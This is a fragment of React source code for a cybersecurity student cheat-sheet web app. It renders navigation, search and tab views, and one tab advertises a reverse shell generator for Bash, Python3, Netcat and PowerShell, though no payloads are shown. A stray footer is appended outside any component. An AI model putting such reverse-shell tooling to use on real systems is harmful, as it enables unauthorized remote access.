            className="rounded-md border border-zinc-800 p-2 text-zinc-400 hover:text-emerald-400 md:hidden"
            aria-label="Toggle navigation"
          >
            {mobileNavOpen ? (
              <X className="h-4 w-4" />
            ) : (
              <Menu className="h-4 w-4" />
            )}
          </button>

          <div className="flex items-center gap-2">
            <div className="flex h-8 w-8 items-center justify-center rounded-md border border-emerald-500/40 bg-emerald-500/10 text-emerald-400">
              <SquareTerminal className="h-4 w-4" />
            </div>
            <div className="leading-tight">
              <p className="text-sm font-bold tracking-tight text-zinc-100">
                Cybersec<span className="text-emerald-400">_</span>Field Manual
              </p>
              <p className="hidden text-[11px] text-zinc-500 sm:block">
                student cheat sheet &amp; toolkit
              </p>
            </div>
          </div>

          <div className="ml-auto flex w-full max-w-md items-center">
            <div className="relative w-full">
              <Search className="pointer-events-none absolute left-3 top-1/2 h-4 w-4 -translate-y-1/2 text-zinc-500" />
              <input
                ref={searchRef}
                value={query}
                onChange={(e) => setQuery(e.target.value)}
                placeholder="Search commands, payloads, tags…"
                spellCheck={false}
                className="w-full rounded-md border border-zinc-800 bg-zinc-900/70 py-2 pl-9 pr-14 text-sm text-zinc-200 outline-none placeholder:text-zinc-600 focus:border-emerald-500/50 focus:ring-1 focus:ring-emerald-500/30"
              />
              {!query && (
                <kbd className="pointer-events-none absolute right-2.5 top-1/2 -translate-y-1/2 rounded border border-zinc-700 bg-zinc-950 px-1.5 py-0.5 text-[10px] text-zinc-500">
                  /
                </kbd>
              )}
              {query && (
                <button
                  onClick={() => setQuery("")}
                  className="absolute right-2.5 top-1/2 -translate-y-1/2 text-zinc-500 hover:text-zinc-300"
                  aria-label="Clear search"
                >
                  <X className="h-3.5 w-3.5" />
                </button>
              )}
            </div>
          </div>
        </div>

        {/* Mobile tab pills */}
        <div
          className={[
            "gap-2 overflow-x-auto border-t border-zinc-900 px-4 py-2 sm:px-6 md:hidden",
            mobileNavOpen ? "flex" : "hidden",
          ].join(" ")}
        >
          {TAB_ORDER.map((tab) => {
            const meta = CATEGORY_META[tab];
            const Icon = meta.icon;
            const active = activeTab === tab;
            return (
              <button
                key={tab}
                onClick={() => selectTab(tab)}
                className={[
                  "flex shrink-0 items-center gap-1.5 rounded-full border px-3 py-1.5 text-xs font-medium transition-colors",
                  active
                    ? "border-emerald-500/50 bg-emerald-500/10 text-emerald-300"
                    : "border-zinc-800 bg-zinc-900/60 text-zinc-400 hover:text-zinc-200",
                ].join(" ")}
              >
                <Icon className="h-3.5 w-3.5" />
                {meta.short}
              </button>
            );
          })}
        </div>
      </header>

      <div className="flex flex-1 gap-6 px-4 py-6 sm:px-6">
        {/* -------------------------- Desktop sidebar -------------------------- */}
        <aside className="hidden w-56 shrink-0 md:block">
          <nav className="sticky top-24 flex flex-col gap-1">
            {TAB_ORDER.map((tab) => {
              const meta = CATEGORY_META[tab];
              const Icon = meta.icon;
              const active = activeTab === tab;
              const count =
                tab === "all"
                  ? CHEAT_SHEET_DATA.length
                  : tab === "shell" || tab === "cidr"
                  ? null
                  : CHEAT_SHEET_DATA.filter((e) => e.category === tab).length;
              return (
                <button
                  key={tab}
                  onClick={() => selectTab(tab)}
                  className={[
                    "group flex items-center gap-2.5 rounded-md border px-3 py-2 text-left text-sm transition-all",
                    active
                      ? "border-emerald-500/40 bg-emerald-500/10 text-emerald-300"
                      : "border-transparent text-zinc-400 hover:border-zinc-800 hover:bg-zinc-900/60 hover:text-zinc-200",
                  ].join(" ")}
                >
                  <Icon
                    className={[
                      "h-4 w-4 shrink-0",
                      active
                        ? "text-emerald-400"
                        : "text-zinc-500 group-hover:text-zinc-300",
                    ].join(" ")}
                  />
                  <span className="flex-1 truncate">{meta.label}</span>
                  {count !== null && (
                    <span className="text-[11px] text-zinc-600">{count}</span>
                  )}
                </button>
              );
            })}
          </nav>
        </aside>

        {/* -------------------------- Main content -------------------------- */}
        <main className="min-w-0 flex-1">
          {isSearching ? (
            <SearchResultsView
              query={query}
              results={searchResults}
              copiedId={copiedId}
              onCopy={copy}
            />
          ) : (
            <TabContent
              tab={activeTab}
              entries={entriesForTab}
              copiedId={copiedId}
              onCopy={copy}
              onSelectTab={selectTab}
            />
          )}
        </main>
      </div>

      <footer className="border-t border-zinc-900 px-4 py-4 text-center text-[11px] text-zinc-600 sm:px-6">
        Built for authorized security testing, CTFs, and coursework. Always
        get permission before you scan.
      </footer>
    </div>
  );
}

/* ------------------------------------------------------------------ */
/*  Content sub-views                                                   */
/* ------------------------------------------------------------------ */

function SectionHeading({
  icon: Icon,
  title,
  subtitle,
}: {
  icon: LucideIcon;
  title: string;
  subtitle?: string;
}) {
  return (
    <div className="mb-4 flex items-center gap-2.5">
      <Icon className="h-4 w-4 text-emerald-400" />
      <div>
        <h2 className="text-base font-semibold text-zinc-100">{title}</h2>
        {subtitle && (
          <p className="text-[12.5px] text-zinc-500">{subtitle}</p>
        )}
      </div>
    </div>
  );
}

function CardGrid({
  entries,
  copiedId,
  onCopy,
}: {
  entries: CheatEntry[];
  copiedId: string | null;
  onCopy: (id: string, text: string) => void;
}) {
  return (
    <div className="grid gap-4 sm:grid-cols-2 xl:grid-cols-3">
      {entries.map((entry) => (
        <EntryCard
          key={entry.id}
          entry={entry}
          copiedId={copiedId}
          onCopy={onCopy}
        />
      ))}
    </div>
  );
}

function UtilityTeaser({
  tab,
  onSelectTab,
}: {
  tab: TabId;
  onSelectTab: (tab: TabId) => void;
}) {
  const meta = CATEGORY_META[tab];
  const Icon = meta.icon;
  const copy =
    tab === "shell"
      ? "Generate ready-to-copy Bash, Python3, Netcat & PowerShell reverse shells for any LHOST/LPORT."
      : "CIDR subnet reference, RFC 1918 ranges, plus a Base64 / URL / SHA-256 encoder playground.";
  return (
    <button
      onClick={() => onSelectTab(tab)}
      className="group flex items-center justify-between gap-3 rounded-lg border border-dashed border-zinc-800 bg-zinc-900/30 p-4 text-left transition-colors hover:border-emerald-500/40 hover:bg-emerald-500/5"
    >
      <div className="flex items-center gap-3">
        <div className="flex h-9 w-9 shrink-0 items-center justify-center rounded-md border border-zinc-800 bg-zinc-950 text-emerald-400">
          <Icon className="h-4 w-4" />
        </div>
        <div>
          <p className="text-sm font-semibold text-zinc-100">
            {meta.label}
            <span className="ml-2 rounded border border-zinc-700 px-1.5 py-0.5 text-[9px] uppercase tracking-wide text-zinc-500">
              Utility
            </span>
          </p>
          <p className="mt-0.5 max-w-md text-[12.5px] text-zinc-500">{copy}</p>
        </div>
      </div>
      <ArrowRight className="h-4 w-4 shrink-0 text-zinc-600 transition-transform group-hover:translate-x-0.5 group-hover:text-emerald-400" />
    </button>
  );
}

function TabContent({
  tab,
  entries,
  copiedId,
  onCopy,
  onSelectTab,
}: {
  tab: TabId;
  entries: CheatEntry[];
  copiedId: string | null;
  onCopy: (id: string, text: string) => void;
  onSelectTab: (tab: TabId) => void;
}) {
  if (tab === "shell") {
    return (
      <div>
        <SectionHeading
          icon={CATEGORY_META.shell.icon}
          title="Reverse Shell Generator"
          subtitle="Fill in your listener's IP and port to build ready-to-fire one-liners."
        />
        <ReverseShellGenerator copiedId={copiedId} onCopy={onCopy} />
      </div>
    );
  }

  if (tab === "cidr") {
    return (
      <div className="flex flex-col gap-8">
        <div>
          <SectionHeading
            icon={CATEGORY_META.cidr.icon}
            title="CIDR & Networking Reference"
            subtitle="Subnet sizes from /32 down to /8, plus RFC 1918 private ranges."
          />
          <CidrReferenceTable />
        </div>
        <div>
          <SectionHeading
            icon={Binary}
            title="Hash & Encoder Playground"
            subtitle="Base64, URL encoding, and a client-side SHA-256 calculator."
          />
          <HashEncoderPlayground copiedId={copiedId} onCopy={onCopy} />
        </div>
      </div>
    );
  }

  if (tab === "all") {
    const categories: CardCategory[] = [
      "cli",
      "nmap",
      "ports",
      "websec",
      "acronyms",
    ];
    return (
      <div className="flex flex-col gap-10">
        <div className="grid gap-3 sm:grid-cols-2">
          <UtilityTeaser tab="shell" onSelectTab={onSelectTab} />
          <UtilityTeaser tab="cidr" onSelectTab={onSelectTab} />
        </div>
        {categories.map((cat) => {
          const meta = CATEGORY_META[cat];
          const catEntries = entries.filter((e) => e.category === cat);
          if (catEntries.length === 0) return null;
          return (
            <div key={cat}>
              <SectionHeading icon={meta.icon} title={meta.label} />
              <CardGrid
                entries={catEntries}
                copiedId={copiedId}
                onCopy={onCopy}
              />
            </div>
          );
        })}
      </div>
    );
  }

  const meta = CATEGORY_META[tab];
  return (
    <div>
      <SectionHeading icon={meta.icon} title={meta.label} />
      {entries.length > 0 ? (
        <CardGrid entries={entries} copiedId={copiedId} onCopy={onCopy} />
      ) : (
        <EmptyState message={`No entries in ${meta.label} yet.`} />
      )}
    </div>
  );
}

function SearchResultsView({
  query,
  results,
  copiedId,
  onCopy,
}: {
  query: string;
  results: CheatEntry[];
  copiedId: string | null;
  onCopy: (id: string, text: string) => void;
}) {
  return (
    <div>
      <div className="mb-4 flex items-center gap-2.5">
        <Search className="h-4 w-4 text-emerald-400" />
        <div>
          <h2 className="text-base font-semibold text-zinc-100">
            Results for &ldquo;{query}&rdquo;
          </h2>
          <p className="text-[12.5px] text-zinc-500">
            {results.length} {results.length === 1 ? "match" : "matches"}{" "}
            across all categories
          </p>
        </div>
      </div>
      {results.length > 0 ? (
        <CardGrid entries={results} copiedId={copiedId} onCopy={onCopy} />
      ) : (
        <EmptyState message="No commands, payloads, or acronyms matched that search." />
      )}
    </div>
  );
}

function EmptyState({ message }: { message: string }) {
  return (
    <div className="flex flex-col items-center gap-2 rounded-lg border border-dashed border-zinc-800 py-16 text-center">
      <Info className="h-5 w-5 text-zinc-600" />
      <p className="text-sm text-zinc-500">{message}</p>
    </div>
  );
}


<footer className="w-full text-center py-6 text-xs text-zinc-500 border-t border-zinc-800 mt-12">
  <p>
    Created by <span className="text-emerald-400 font-mono font-medium">Abed.exe</span> • <span className="text-zinc-400">v2.0</span>
  </p>
</footer>